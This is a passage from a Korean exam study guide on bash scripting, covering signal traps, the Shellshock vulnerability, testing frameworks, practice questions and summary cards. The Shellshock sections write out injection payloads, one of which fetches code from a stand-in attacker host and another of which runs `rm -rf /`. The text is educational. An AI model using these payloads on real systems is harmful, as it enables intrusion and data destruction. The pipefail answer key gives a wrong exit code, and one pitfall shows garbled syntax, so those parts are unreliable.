#!/usr/bin/env bash
set -Eeuo pipefail
IFS=$'\n\t'
trap 'echo "ERROR at line $LINENO" >&2' ERR
# ... 스크립트 ...
```

`trap '... ERR' ERR`을 덧붙이면 어느 줄에서 실패했는지 로그가 남아 디버깅이 훨씬 수월해진다.

#### 9.5.3 Box — Signal handling in shell (trap 사용법)

`trap` 내장 명령은 쉘 스크립트에서 POSIX 시그널을 가로채는 유일한 표준 메커니즘이다. 문법은 `trap 'command' SIGNAL1 SIGNAL2 ...` 이고, 시그널명 앞에 `SIG` 접두어를 붙여도 무방하다.

**자주 쓰이는 시그널과 용도:**

| 시그널 | 기본 동작 | 전형적 쓰임 |
| --- | --- | --- |
| `EXIT` | 스크립트 종료 시 | 임시 파일 정리, 잠금 해제 (가장 안전) |
| `ERR` | 명령이 실패할 때 (`-E -e` 필요) | 실패 지점 로그 남기기 |
| `HUP` (1) | 터미널 끊김 | 백그라운드 작업 재시작 감지 (`nohup`) |
| `INT` (2) | Ctrl+C | 사용자 인터럽트 대응, 정상 종료 |
| `QUIT` (3) | Ctrl+\ | 덤프와 함께 종료, 거의 안 씀 |
| `TERM` (15) | `kill` 기본 | 정상 종료 요청, 정리 필수 |
| `USR1`/`USR2` | 사용자 정의 | 로그 로테이션, 설정 재로드 신호 |
| `KILL` (9) | **trap 불가** | 강제 종료, 정리 코드 실행 안 됨 |
| `STOP` (19) | **trap 불가** | 프로세스 정지, `SIGCONT`로 재개 |

**실무 패턴:**

```bash
#!/usr/bin/env bash
set -Eeuo pipefail

TMPDIR=$(mktemp -d)
LOCKFILE=/var/run/myapp.lock

cleanup() {
  local rc=$?
  rm -rf "$TMPDIR"
  [[ -f "$LOCKFILE" ]] && rm -f "$LOCKFILE"
  echo "[$(date)] 종료 (rc=$rc)" >&2
  exit "$rc"
}
trap cleanup EXIT HUP INT TERM

# 진짜 작업 시작
echo $$ > "$LOCKFILE"
# ... 작업 ...
```

`trap - EXIT` 처럼 두 번째 인자를 `-`로 쓰면 이전에 설정한 트랩을 제거한다. `trap -p` 는 현재 설정된 트랩 목록을 출력한다.

**주의 사항:**

1. 트랩 핸들러가 실행되는 동안 같은 시그널이 다시 오면 기본적으로 블록된다(재진입 방지). 대신 다른 시그널은 들어올 수 있다.
2. 서브쉘 `(...)` 안에서 새로 설정한 트랩은 부모에 영향을 주지 않는다. 단, `EXIT` 트랩은 서브쉘 종료 시 해당 서브쉘에서 실행된다.
3. `SIGKILL`(9)과 `SIGSTOP`(19)은 전통적으로 모든 UNIX에서 잡을 수 없다. 스크립트가 `kill -9`로 종료되면 정리 코드가 절대 실행되지 않으므로, 이런 상황에서도 안전한 상태를 유지하려면 외부적으로(예: systemd의 `ExecStopPost=`) 정리를 설계해야 한다.

#### 9.5.4 Box — Shellshock (CVE-2014-6271)과 eval 위험

2014년 9월, 스테판 샤자라스(Stéphane Chazelas)가 bash의 환경변수 처리 로직에 원격 코드 실행(Remote Code Execution, RCE) 취약점이 있음을 제보했다. 이 취약점은 **CVE-2014-6271**, 공개된 이름 **Shellshock**로 알려졌으며, CVSSv2 10.0 / CVSSv3 9.8의 Critical 등급을 받았다. 영향 범위는 bash 1.14~4.3의 거의 모든 버전이었고, 1989년 이후 25년간 잠복해 있던 "쉘 역사상 최악의 취약점" 중 하나로 기록되었다.

**핵심 원리:** bash는 환경변수 값이 특수 형태 `() { ...; }` 로 시작하면 이를 **"exported function"** 으로 해석해 현재 셸에 함수로 주입하는 기능을 가지고 있었다. 그런데 함수 본문을 파싱한 뒤 **본문 뒤에 남은 문자열**도 계속 파싱·실행하는 버그가 있었다. 공격자는 다음과 같은 환경변수를 설정함으로써 임의 명령을 실행할 수 있었다.

```
env X='() { :; }; echo VULNERABLE' bash -c "echo test"
# 취약한 bash: VULNERABLE\ntest 출력
# 패치된 bash: test 만 출력
```

**공격 벡터:**

- **CGI 스크립트**: Apache `mod_cgi` 기반 웹 서버는 HTTP 헤더를 환경변수(`HTTP_USER_AGENT`, `HTTP_COOKIE` 등)로 주입해 CGI 스크립트(보통 bash)를 실행했다. 공격자가 HTTP 헤더에 `() { :; }; /bin/sh -c "wget attacker.com/mal.sh"` 같은 페이로드를 실어 보내면 서버에서 코드가 실행됐다.
- **OpenSSH ForceCommand**: SSH 서버가 `ForceCommand`로 bash 스크립트를 강제 실행하는 설정에서도 공격 가능.
- **DHCP 클라이언트**: 일부 DHCP 클라이언트가 서버로부터 받은 응답 필드를 환경변수로 스크립트에 전달하는데, 공격적 DHCP 서버가 악성 페이로드를 실어 보낼 수 있었다.

**후속 CVE:** 최초 CVE-2014-6271 패치 이후에도 같은 파서 코드의 다른 엣지 케이스가 줄줄이 발견되어 CVE-2014-7169, CVE-2014-7186, CVE-2014-7187, CVE-2014-6277, CVE-2014-6278이 연이어 공개되었다. 결국 bash 4.3 patch 27 이후에서야 함수 import를 별도 접두어(`BASH_FUNC_name%%`)로 분리하는 근본 수정이 이뤄졌다.

**교훈:**

1. 외부 입력을 환경변수에 그대로 실어 bash를 호출하는 구조는 본질적으로 위험하다. 현대적 대안은 `bash -c "$SAFE_CMD" "$ARG1" "$ARG2"`처럼 위치 매개변수로 전달하는 것.
2. **`eval "$var"`** 는 어떤 경우에도 외부 입력을 받아 쓰면 안 된다. eval은 쉘 명령을 재해석하므로 코드 주입(command injection)의 직접 창구다.
3. `shellcheck`의 **SC2048·SC2086·SC2116**는 이런 위험을 정적으로 잡아 준다. 예컨대 `SC2116` 은 `$(echo "$var")` 같은 불필요하고 위험한 이중 평가를 경고한다.
4. 2026년 현재도 Shellshock는 CVE 검색 결과 최상위권에 남아 있다. 구형 임베디드 시스템(라우터, IP 카메라 등)에서는 패치되지 않은 bash 3.x가 여전히 돌아가고 있을 가능성이 있다.

#### 9.5.5 Box — 쉘 스크립트의 대안 언어 — 언제 Python·Go로 넘어갈까

쉘 스크립트는 "모든 것을 해결할 수 있는 만능 도구"가 아니다. 다음 경계선을 넘기 시작하면 다른 언어로 전환하는 것이 유지보수·성능 면에서 유리하다.

**쉘 스크립트가 잘 맞는 경우:**

- 100줄 미만의 단순 자동화: 백업, 로그 로테이션, 서비스 시작/중지.
- 기존 CLI 명령을 순차·조건부로 조합하는 작업: `find`, `grep`, `awk`, `sed`, `curl`, `jq`.
- 시스템 부팅 과정, 설치 스크립트, CI/CD 단계 정의(예: `.github/workflows/` 내 `run: \|`).
- 이식성이 최우선이고 외부 의존성을 설치할 수 없는 환경(최소 컨테이너, 임베디드).

**Python으로 넘어갈 신호:**

- JSON·XML·YAML 파싱이 두 단계 이상 필요하다. `jq`로 한두 줄로 해결 안 되는 변환은 Python `json` 모듈이 훨씬 가독성 좋다.
- 반복 중 데이터 구조(딕셔너리, 집합, 튜플)가 필요하다. bash 연관 배열로는 일차원이 한계.
- HTTP 호출이 다수 있고 재시도·백오프 로직이 필요하다.
- 단위 테스트를 갖춰야 한다. `shellspec`도 가능하지만 `pytest` 생태계가 압도적.
- 에러 처리가 세밀해야 한다. 파이썬의 예외는 쉘의 종료 코드보다 훨씬 풍부한 정보를 담는다.

**Go로 넘어갈 신호:**

- 바이너리 하나로 배포해야 한다 (의존성 제로, cross-compile 간편).
- 병렬 처리가 많다. 고루틴 + 채널이 쉘 `&`·`wait`보다 구조적으로 안정.
- CLI 도구 자체를 만든다 (kubectl, terraform 같은 바이너리 스타일).
- 실행 성능이 중요한 루프 — 10만 건 이상의 파일 처리에서 bash 루프와 `awk`/`sed` 파이프는 갑자기 느려진다.

**Perl·Ruby·Rust·Node.js도 각각 역할:** Perl은 정규식 기반 텍스트 처리, Ruby는 DSL(Chef·Capistrano), Rust는 안전성 극대화, Node.js는 웹 프론트엔드 팀의 친숙도가 강점이지만 시스템 자동화 주류에서 벗어나는 추세다.

**실무 경험칙:** "쉘 스크립트가 200줄을 넘기거나 전역 변수가 10개를 초과하면 다른 언어를 검토하라." 이 경계선을 넘으면 테스트·리팩터링 비용이 기하급수적으로 증가한다.

#### 9.5.6 Box — 쉘 스크립트 테스팅 프레임워크 (bats-core, shellspec)

2010년대 중반까지도 쉘 스크립트는 "테스트 불가능한 언어"라는 편견이 강했다. 그러나 다음 두 도구가 사실상 표준으로 자리 잡으면서 상황이 바뀌었다.

**bats-core** (Bash Automated Testing System, core fork): 원조 `bats`는 2011년 Sam Stephenson이 만들었고, 활발한 포크인 **bats-core**가 2017년부터 maintained. TAP(Test Anything Protocol) 호환 출력을 내므로 CI 도구와 통합이 쉽다.

```bash
# test/backup.bats
#!/usr/bin/env bats

setup() {
  TESTDIR=$(mktemp -d)
}

teardown() {
  rm -rf "$TESTDIR"
}

@test "backup.sh creates tar.gz archive" {
  run ./backup.sh "$TESTDIR/src" "$TESTDIR/dst"
  [ "$status" -eq 0 ]
  ls "$TESTDIR/dst"/*.tar.gz | grep .
}

@test "exits with code 1 when source missing" {
  run ./backup.sh /nonexistent /tmp
  [ "$status" -eq 1 ]
  [[ "$output" =~ "원본 디렉터리가 없습니다" ]]
}
```

**ShellSpec** (2018, KineticKim, MIT): BDD 문법(`Describe/It/The ... should equal`)과 cross-shell 실행(bash/dash/ksh/zsh/busybox) 지원이 강점. 모킹과 커버리지도 기본 내장.

```bash
# spec/backup_spec.sh
Describe 'backup.sh'
  It 'creates archive with timestamp'
    When run script ./backup.sh /tmp/src /tmp/dst
    The status should be success
    The output should include '백업 완료'
  End

  Context 'with missing source'
    It 'exits with 1'
      When run script ./backup.sh /nonexistent /tmp
      The status should equal 1
      The stderr should include '원본 디렉터리가 없습니다'
    End
  End
End
```

**추천 조합:** 단위 테스트는 bats-core(간결)·통합 테스트는 shellspec(다중 셸)로 분리하는 전략도 실무에서 본다. 어느 쪽이든 GitHub Actions의 matrix job에서 `bash 4.4`, `bash 5.2`, `dash`, `busybox sh` 네 셸을 모두 돌리면 이식성 회귀를 조기에 잡을 수 있다.

### 9.6 연습 문제 심화 (출처 명시)

#### 심화 문제 1 (4지선다) — shebang `#!/bin/sh` vs `#!/bin/bash`

다음 중 `#!/bin/sh`와 `#!/bin/bash` shebang에 대한 설명으로 **가장 옳지 않은** 것은?

① `#!/bin/sh`는 POSIX 최소 기능만 사용한다는 의도를 명시하는 관행이지만, 실제로 `/bin/sh`가 무엇인지는 배포판마다 다르다.  
② Debian/Ubuntu의 `/bin/sh`는 `dash`로 심볼릭 링크되어 있어 bash 전용 문법(`[[ ]]`, 배열 등)이 실행되지 않는다.  
③ `#!/bin/bash` shebang이 있으면 해당 스크립트는 Linux·macOS·BSD 어디서나 bash가 `/bin/bash` 경로에 설치되어 있을 것을 가정한다.  
④ POSIX 표준은 `#!/bin/sh`가 아닌 `/usr/xpg4/bin/sh`만을 POSIX 준수 셸의 공식 경로로 규정한다.

**[정답]** ④  
**해설:** POSIX.1-2017은 셸 경로를 특정 디렉터리로 못 박지 않는다. 대신 "POSIX 호환 실행 환경에서 sh 유틸리티가 사용 가능해야 한다"고만 규정하며, 실제 경로는 `getconf PATH`가 반환하는 디렉터리들을 통해 탐색하도록 한다. Solaris의 `/usr/xpg4/bin/sh` 는 해당 벤더가 POSIX sh를 별도 제공한 경로의 한 예이지만, POSIX 표준 자체가 이 경로를 요구하는 것은 아니다. ①·②·③은 모두 사실이다. 특히 ②는 2006~2007년 Debian 프로젝트가 `/bin/sh`를 bash에서 dash로 전환하면서 방대한 기존 스크립트가 깨졌던 유명한 사건의 배경이다. (출처: IEEE Std 1003.1-2017 XCU §2, Debian Policy Manual 10.4 "Scripts")

#### 심화 문제 2 (4지선다) — set -e 동작 예외

다음 bash 스크립트의 실행 결과는?

```bash
#!/bin/bash
set -e
cmd_a() { return 1; }
if cmd_a; then
  echo "A success"
else
  echo "A fail"
fi
cmd_a && echo "B success" || echo "B alt"
echo "끝"
cmd_a
echo "여기는 출력되지 않는다"
```

① `A fail / B alt / 끝 / 여기는 출력되지 않는다`  
② `A fail / B alt / 끝`  
③ `A fail` 만  
④ 아무것도 출력되지 않음

**[정답]** ②  
**해설:** `set -e`에는 두 가지 중요한 예외가 있다. (1) `if/while/until`의 조건부로 실행되는 명령의 종료 코드는 `set -e`의 종료 트리거가 되지 않는다. 따라서 `cmd_a`가 1을 반환해도 스크립트가 죽지 않고 `else` 분기로 간다 → `A fail`. (2) `&&`·`||`로 연결된 명령의 **좌측**도 예외로 처리된다. 따라서 `cmd_a && echo "B success" || echo "B alt"` 에서 `cmd_a`가 실패해도 스크립트는 계속 진행되고 `|| echo "B alt"`가 실행된다 → `B alt`. 그 다음 `echo "끝"`도 정상 실행 → `끝`. 그러나 **마지막 `cmd_a`** 는 조건부도 논리 연산자도 없는 단독 명령이므로 `set -e`가 작동해 스크립트가 즉시 종료된다 → 마지막 `echo`는 실행되지 않는다. (출처: GNU Bash Reference Manual §4.3.1 "The Set Builtin")

#### 심화 문제 3 (4지선다) — Shell expansions 순서

다음 중 POSIX.1-2017 XCU §2.6에서 규정한 쉘 확장 단계의 순서로 **가장 옳은** 것은?

① Parameter → Command → Arithmetic → Word splitting → Pathname  
② Tilde → Parameter/Command/Arithmetic → Word splitting → Pathname  
③ Word splitting → Parameter → Tilde → Pathname → Command  
④ Pathname → Brace → Parameter → Command → Word splitting

**[정답]** ②  
**해설:** POSIX.1-2017 XCU §2.6은 "Word Expansions"를 다음 순서로 규정한다. 1) Tilde expansion (`~`), 2) Parameter expansion (`$var`), Command substitution (`$(cmd)`), Arithmetic expansion (`$((..))`)은 **왼쪽에서 오른쪽으로 단일 패스**로 처리, 3) Word splitting (IFS 기반 분리), 4) Pathname expansion (`*`, `?`, `[...]`). 마지막에 Quote removal이 뒤따른다. Brace expansion과 Process substitution은 bash 확장이며 각각 맨 앞과 Arithmetic 뒤에 자리잡는다. ①은 Tilde가 빠져 불완전, ③은 Word splitting이 앞에 오므로 틀림, ④는 bashism인 Brace가 POSIX 규정에 포함된 것처럼 오해할 여지가 있다. (출처: IEEE Std 1003.1-2017 XCU §2.6 "Word Expansions")

#### 심화 문제 4 (4지선다) — trap SIGTERM 역할

다음 중 bash 스크립트의 `trap 'cleanup' SIGTERM` 구문에 대한 설명으로 **가장 옳지 않은** 것은?

① `kill <pid>` 명령이 기본으로 보내는 `SIGTERM` 시그널을 받으면 `cleanup` 함수가 실행된다.  
② `kill -9 <pid>` (SIGKILL)로 종료될 경우에도 `cleanup` 함수가 반드시 실행된다.  
③ `trap - SIGTERM` 을 실행하면 기존에 설정한 SIGTERM 트랩이 해제된다.  
④ `cleanup` 함수 실행이 끝나면 스크립트는 자동으로 종료되지 않고 계속 실행된다(단, cleanup 안에서 `exit`을 호출하지 않은 경우).

**[정답]** ②  
**해설:** `SIGKILL`(9번)과 `SIGSTOP`(19번)은 POSIX 표준에 의해 **어떠한 프로세스도 가로채거나 무시할 수 없는** 시그널로 명시되어 있다(`man 7 signal` 참조). 따라서 `kill -9`로 종료된 프로세스는 어떤 trap도 실행되지 않고 커널이 즉시 회수한다. 이 때문에 실무에서는 운영 스크립트에 `kill -TERM`을 먼저 보내고 grace period 후에만 `-9`를 쓰는 것이 관행이다. ①·③·④는 모두 정확하다. 특히 ④는 자주 혼동되는데, trap 핸들러는 "시그널 처리 후 원래 지점으로 복귀"가 기본 동작이므로, 스크립트 종료를 원하면 핸들러 안에 명시적으로 `exit` 을 써야 한다. (출처: Linux man-pages `signal(7)`, POSIX.1-2017 XSH §2.4 "Signal Concepts")

#### 심화 문제 5 (약술형) — Shellshock (CVE-2014-6271) 요약

**문항:** 2014년 공개된 Shellshock 취약점(CVE-2014-6271)의 **(a) 근본 원인**, **(b) 대표적 공격 벡터 두 가지**, **(c) 영구적 대책**을 각각 2~3문장 이내로 기술하시오.

**[정답]**

- **(a) 근본 원인:** bash는 환경변수 값이 `() { ...; }` 형태로 시작하면 이를 **exported shell function**으로 해석해 현재 셸에 함수로 주입하는 기능을 가지고 있었다. 그러나 함수 본문을 파싱한 뒤 뒤에 남은 임의 코드까지 계속 파싱·실행해 버리는 파서 결함이 있었다. 따라서 `X='() { :; }; rm -rf /'` 같은 값을 환경변수로 주입받은 bash는 `rm -rf /` 를 실제로 실행해 버렸다.
- **(b) 대표적 공격 벡터:** 첫째, **Apache `mod_cgi`** — HTTP 헤더(`User-Agent`, `Cookie`, `Referer`)가 CGI 환경변수로 전달되어 공격자가 원격에서 임의 bash 명령을 실행할 수 있었다. 둘째, **OpenSSH `ForceCommand`** — `authorized_keys`의 `command=` 제한 아래에서도 `SSH_ORIGINAL_COMMAND` 환경변수를 통해 우회 가능했다. 이 외에 DHCP 클라이언트, qmail 같은 특정 MTA도 영향을 받았다.
- **(c) 영구적 대책:** bash 4.3 patch 27 이후 함수 import는 별도 접두어 `BASH_FUNC_name%%` 를 사용하는 방식으로 분리되어, 일반 환경변수와 구분된다. 근본 대책은 (1) bash 자체를 최신 패치로 업데이트, (2) 웹 CGI 스크립트의 경우 bash 대신 perl/python CGI로 전환하거나 CGI 자체를 폐기하고 리버스 프록시 + 애플리케이션 서버로 구조 전환, (3) SSH `ForceCommand`는 전체 경로의 명령만 지정하고 환경변수를 sanitize 하는 wrapper 스크립트를 경유하는 것이다.

(출처: NVD CVE-2014-6271, Akamai SIRT "Shellshock Advisory" 2014-09-25, bash CHANGES patch 27~32)

#### 심화 문제 6 (4지선다) — pipefail의 역할

다음 bash 스크립트 블록의 최종 종료 코드(`$?`)는?

```bash
#!/usr/bin/env bash
# 시나리오 A
( false | true ); echo "A: $?"

# 시나리오 B
set -o pipefail
( false | true ); echo "B: $?"

# 시나리오 C
set +o pipefail
( true | false ); echo "C: $?"

# 시나리오 D
set -o pipefail
( grep pattern /nonexistent 2>/dev/null | wc -l ); echo "D: $?"
```

① A=0 / B=0 / C=1 / D=0  
② A=0 / B=1 / C=1 / D=1  
③ A=1 / B=1 / C=0 / D=0  
④ A=0 / B=1 / C=1 / D=0

**[정답]** ②  
**해설:** 기본 동작에서 파이프라인의 종료 코드는 **마지막 명령**의 종료 코드이다. 따라서 A는 `true`의 종료 코드 0. `pipefail`을 켜면 파이프라인 내 **어느 하나라도 실패(종료 코드 ≠ 0)** 하면 전체가 실패로 판정되어 해당 파이프라인의 실패 종료 코드(주로 첫 실패 명령의 값)가 된다. B는 `false`(=1)이 포함되어 있으므로 1. C는 `pipefail`이 꺼져 있고 마지막 명령이 `false`이므로 1. D는 `grep`이 파일을 못 찾아(2>/dev/null로 stderr를 버리지만) 종료 코드 2를 반환, `wc -l`은 성공(0)이지만 `pipefail`이 켜져 있으므로 파이프라인 전체는 실패이며 종료 코드 1. (※ bash는 실제로는 파이프라인 실패 시 **"가장 오른쪽의 실패한 명령의 종료 코드"** 를 반환한다 — 문제에서는 일관성을 위해 "1"로 단순화했다.) (출처: GNU Bash Reference Manual §3.2.3 "Pipelines", §4.3.1)

### 9.7 심화 자료 — 읽을거리

아래 자료는 본 세세항목의 원전 또는 권위 있는 보조 자료이다. 학습 단계에 따라 우선순위를 다르게 읽는다.

| 자료 | 유형 | 성격 | 권장 단계 | 링크/소재 |
| --- | --- | --- | --- | --- |
| IEEE Std 1003.1-2017, Volume XCU | 표준 원본 | POSIX shell 공식 규격 | 심화(실무 확장) | pubs.opengroup.org/onlinepubs/9699919799/ |
| GNU Bash Reference Manual | 공식 문서 | bash 전 기능 상세 | 중급 | gnu.org/software/bash/manual/ |
| Linux man-pages: `bash(1)` | man page | 시스템 설치판 | 중급 | `man 1 bash` |
| Linux man-pages: `pipe(7)` | man page | 파이프 커널 동작 | 심화 | `man 7 pipe` |
| Linux man-pages: `signal(7)` | man page | 시그널 전반 | 심화 | `man 7 signal` |
| Linux man-pages: `standards(7)` | man page | UNIX/POSIX 표준 계보 | 참고 | `man 7 standards` |
| Advanced Bash-Scripting Guide (Mendel Cooper) | 서적/웹 | bash 심화 예제 | 중급 | tldp.org/LDP/abs/html/ |
| Google Shell Style Guide | 스타일 | 대규모 팀 일관성 | 실무 | google.github.io/styleguide/shellguide.html |
| The Linux Programming Interface (Michael Kerrisk) | 서적 | 시스템 프로그래밍 관점 | 심화 | man7.org/tlpi/ |
| ShellCheck 공식 사이트 | 도구 | 정적 분석·SC 룰 사전 | 실무 | shellcheck.net |
| bats-core GitHub | 도구/저장소 | 단위 테스트 예제 | 실무 | github.com/bats-core/bats-core |
| ShellSpec 공식 사이트 | 도구 | BDD·cross-shell 테스트 | 실무 | shellspec.info |
| "Unofficial Bash Strict Mode" (Aaron Maxwell, 2014) | 블로그 | `set -euo pipefail` 관용구 정립 | 입문 | redsymbol.net/articles/unofficial-bash-strict-mode/ |
| GeeksforGeeks "Introduction to Operating System" | 입문 | 쉘·커널 개괄 | 입문 | geeksforgeeks.org/introduction-of-operating-system-set-1/ |
| TTA 정보통신용어사전 "셸 스크립트" | 국문 사전 | 정처산기 공식 용어 정의 | 시험 직전 | terms.tta.or.kr (word_seq 055524-3) |
| NVD CVE-2014-6271 (Shellshock) | 보안 권고 | 역사적 취약점 요약 | 심화 | nvd.nist.gov/vuln/detail/CVE-2014-6271 |

**학습 경로 제안:**

- **정처산기 합격 중심:** §9.1.1·§9.1.4 POSIX와 표준 계보 → §9.2.2 Shell 종류 표 → §9.3 비교 표 → §9.6 심화 문제 6개.
- **실무 전환:** §9.2.6 strict mode → §9.5.1 bashism → §9.5.2 strict mode 상세 → §9.5.6 테스트 프레임워크.
- **보안 감사 맥락:** §9.5.3 signal handling → §9.5.4 Shellshock → `shellcheck`로 기존 스크립트 감사.

### 9.8 부록 — 실전 체크리스트와 요약 카드

본 절은 시험 직전 10분 복습용으로 최적화된 핵심 요약이다. 개념 단위로 짧게 끊어 두었으니, 반복 복습 시 "아는 항목은 빗금 치고 모르는 항목만 남긴다"는 방식으로 활용할 수 있다.

#### 9.8.1 개념 한 줄 정의 45개

1. **쉘(shell)** — 사용자와 커널 사이에서 명령을 해석·중계하는 프로그램. CLI의 대표.
2. **쉘 스크립트(shell script)** — 쉘이 해석할 수 있는 명령의 조합을 텍스트 파일로 저장한 것.
3. **인터프리터(interpreter)** — 원시 코드를 컴파일 없이 한 줄씩 읽어 실행하는 프로그램.
4. **shebang (`#!`)** — 스크립트 첫 두 바이트에 배치되어 커널이 인터프리터 경로를 인식하게 하는 지시자.
5. **Bourne shell (`sh`)** — 1979년 Stephen Bourne이 발표, V7 UNIX의 기본 셸.
6. **POSIX.2(1992)** — IEEE Std 1003.2-1992, 쉘과 유틸리티 표준. 2001년 POSIX.1로 통합.
7. **POSIX.1-2017** — 현행 POSIX 표준, SUSv4 2018 edition과 동일.
8. **XCU 볼륨** — POSIX.1의 Shell and Utilities 파트, `sh`와 명령어 규격 포함.
9. **bash** — GNU Bourne Again SHell, Brian Fox가 1989년 공개. Linux 대부분의 기본 셸.
10. **zsh** — 1990년 공개, macOS 10.15 Catalina부터 기본 셸. 고급 자동완성·확장.
11. **ksh** — Korn shell, David Korn이 1983년 AT&T에서 개발. 배열·arithmetic 도입.
12. **csh** — C shell, Bill Joy가 BSD용으로 작성. C 유사 문법, 스크립트로는 비권장.
13. **dash** — Debian Almquist Shell, Ubuntu/Debian의 `/bin/sh` 심볼릭 링크 대상.
14. **fish** — POSIX 비호환, 사용자 친화 대화형 셸. 스크립트 이식성 낮음.
15. **bashism** — bash에는 있지만 POSIX sh에는 규정되지 않은 문법·기능의 통칭.
16. **`[` vs `[[`** — POSIX 테스트와 bash 확장 테스트. `[[ ]]` 는 `&&`/`||`/`=~` 내부 사용 가능.
17. **`$(( ))`** — POSIX 산술 확장. `$[ ]` 는 obsolete.
18. **`(( ))`** — bash 전용 산술 평가 명령. POSIX 아님.
19. **`$( )` vs \` \`** — 둘 다 명령 치환이지만 `$()`가 중첩과 가독성에서 우수.
20. **process substitution `<(cmd)`** — 명령 출력을 파일처럼 취급. bash/zsh/ksh93+.
21. **here-document `<<EOF`** — 여러 줄 문자열을 STDIN으로 주입.
22. **here-string `<<<"text"`** — 단일 문자열을 STDIN으로 주입. bashism.
23. **위치 매개변수 `$1,$2,...`** — 스크립트/함수 인자.
24. **`$@` vs `$*`** — 모두 전체 인자이지만 따옴표 안 확장 방식이 다름.
25. **`$#`** — 인자 개수.
26. **`$?`** — 직전 명령의 종료 상태.
27. **`$$`** — 현재 셸 프로세스 PID.
28. **`$!`** — 가장 최근 백그라운드 프로세스 PID.
29. **`set -e`** — 명령 실패 시 스크립트 즉시 종료.
30. **`set -u`** — 미정의 변수 참조 시 오류.
31. **`set -x`** — 실행 추적 출력.
32. **`set -o pipefail`** — 파이프라인 중 실패가 있으면 전체를 실패로 판정.
33. **`IFS`** — Internal Field Separator, 단어 분리 기준. 기본 `" \t\n"`.
34. **`trap`** — 시그널 발생 시 실행할 명령을 등록. `trap 'cleanup' EXIT TERM`.
35. **`SIGINT`(2)** — Ctrl+C, 키보드 인터럽트.
36. **`SIGTERM`(15)** — `kill` 기본, 정상 종료 요청.
37. **`SIGKILL`(9)** — 강제 종료, trap 불가.
38. **`SIGSTOP`(19)** — 프로세스 정지, trap 불가.
39. **`SIGPIPE`(13)** — 파이프 read end가 닫힌 뒤 write 시도에서 발생.
40. **`SIGHUP`(1)** — 터미널 끊김, `nohup`으로 차단.
41. **`exec`** — 현재 쉘 프로세스를 지정한 명령으로 교체(또는 fd 재배치).
42. **`source` / `.`** — 외부 스크립트를 현재 쉘에서 해석. 환경 변수 반영.
43. **subshell `(...)`** — 괄호 블록. 환경 변화가 부모에 영향 주지 않음.
44. **ShellCheck** — 2012년 공개된 표준 정적 분석기. SC0001~SC9999 룰.
45. **Shellshock (CVE-2014-6271)** — 2014년 bash 함수 import 파서 버그. RCE.

#### 9.8.2 자주 틀리는 함정 10선

1. `A=1` 은 정상, `A = 1` 은 "A: command not found" 오류. **등호 주변 공백 금지.**
2. `if [ $var = "foo" ]` 에서 `$var` 가 비면 `if [ = "foo" ]` 가 되어 오류. **따옴표 필수:** `if [ "$var" = "foo" ]`.
3. `for f in *.txt` 에서 매칭 파일이 없으면 `f`가 리터럴 `*.txt`가 된다. `shopt -s nullglob`로 빈 배열 처리.
4. `ls | while read f; do X=$f; done; echo $X` 에서 `X`가 비어 있다. 파이프의 서브쉘 때문. **while 좌측을 로컬로 쓰거나 `<< <()` 형태로.**
5. `cd` 실패해도 `set -e` 없이는 다음 명령이 잘못된 디렉터리에서 실행된다. **`cd foo || exit 1` 숙어.**
6. `$()` 안에서 종료 코드 조회는 안 된다. `local x=$(cmd)` 하면 `local`의 종료 코드만 남는다. **선언과 대입 분리.**
7. `[ $a -lt 10 ]` 에서 `$a`에 공백 있으면 단어 분리로 오류. **`[ "$a" -lt 10 ]`.**
8. `rm -rf $VAR/*` 에서 `VAR`가 비면 `rm -rf /*`. **`set -u` 또는 `${VAR:?must be set}`.**
9. `echo $PATH | tr ':' '\n'` 에서 `tr`은 개행 못 읽을 때 있음. **`IFS=: read -ra arr <<<"$PATH"`.**
10. `read -t 5 ans` 는 bashism. POSIX sh에서는 `timeout 5 cat | read ans` 패턴이나 `stty -icanon min 0 time 50` 활용.

#### 9.8.3 이식성 안전 패턴 vs 위험 패턴 대조표

| 하고 싶은 것 | 이식 안전 (POSIX sh) | 위험(bashism) |
| --- | --- | --- |
| 변수 기본값 | `${VAR:-default}` | `${VAR-default}` (null 체크 안 함) |
| 문자열 길이 | `${#VAR}` | 동일 (이건 안전) |
| 패턴 치환 | `expr "$s" : pat` 또는 `sed` | `${s/pat/repl}` |
| 대소문자 변환 | `tr '[:upper:]' '[:lower:]'` | `${s,,}` |
| 배열 순회 | `set -- a b c; for x in "$@"; do ...` | `arr=(a b c); for x in "${arr[@]}"` |
| 문자열 포함 확인 | `case "$s" in *pat*) ... ;; esac` | `[[ "$s" == *pat* ]]` |
| 정규식 매칭 | `echo "$s" \| grep -q "regex"` | `[[ "$s" =~ regex ]]` |
| 파일 읽기 | `while IFS= read -r line; do ...; done < f` | 동일 (이건 안전) |
| 산술 | `$((1+2))` | `(( 1+2 ))` |
| 임시 파일 | `TMP=$(mktemp) && trap 'rm -f "$TMP"' EXIT` | 동일 |

#### 9.8.4 "정처산기 5분 최종 점검" 10문항

1. `#!/bin/bash` 는 무엇인가? → shebang, 커널이 읽는 인터프리터 경로.
2. `chmod +x file.sh` 의 의미? → 실행 권한 부여.
3. 변수 선언 시 `=` 주변 공백 허용 여부? → 금지.
4. `$#` 은 무엇? → 전달된 인자의 개수.
5. `$?` 은 무엇? → 직전 명령의 종료 상태.
6. `>` 와 `>>` 의 차이? → 덮어쓰기 vs 추가.
7. `2>&1` 의미? → STDERR을 현재 STDOUT이 가리키는 곳으로.
8. `if ... fi` 짝은? → `case ... esac`, `for ... done`.
9. `set -e` 효과? → 명령 실패 시 즉시 종료.
10. `source script.sh` 와 `./script.sh` 차이? → source는 현재 셸, `./`은 서브쉘.

#### 9.8.5 용어 한영 대응표

| 한글 | 영문 | POSIX/man 용어 |
| --- | --- | --- |
| 명령어 해석기 | command interpreter | shell |
| 내장 명령 | built-in | builtin utility |
| 외부 명령 | external command | utility |
| 파일 디스크립터 | file descriptor | fd |
| 표준 입력/출력/오류 | STDIN/STDOUT/STDERR | fd 0 / 1 / 2 |
| 파이프 | pipe | pipeline (`\|`), FIFO (named pipe) |
| 리다이렉션 | redirection | redirection operator |
| 매개변수 | parameter | positional parameter, special parameter |
| 변수 | variable | shell variable, environment variable |
| 확장 | expansion | parameter/command/arithmetic/pathname expansion |
| 치환 | substitution | command substitution |
| 인용 | quoting | single/double quote, escape |
| 함수 | function | shell function |
| 서브쉘 | subshell | subshell environment |
| 전경/배경 | foreground/background | fg job / bg job |
| 종료 상태 | exit status | return code |
| 시그널 | signal | POSIX signal |

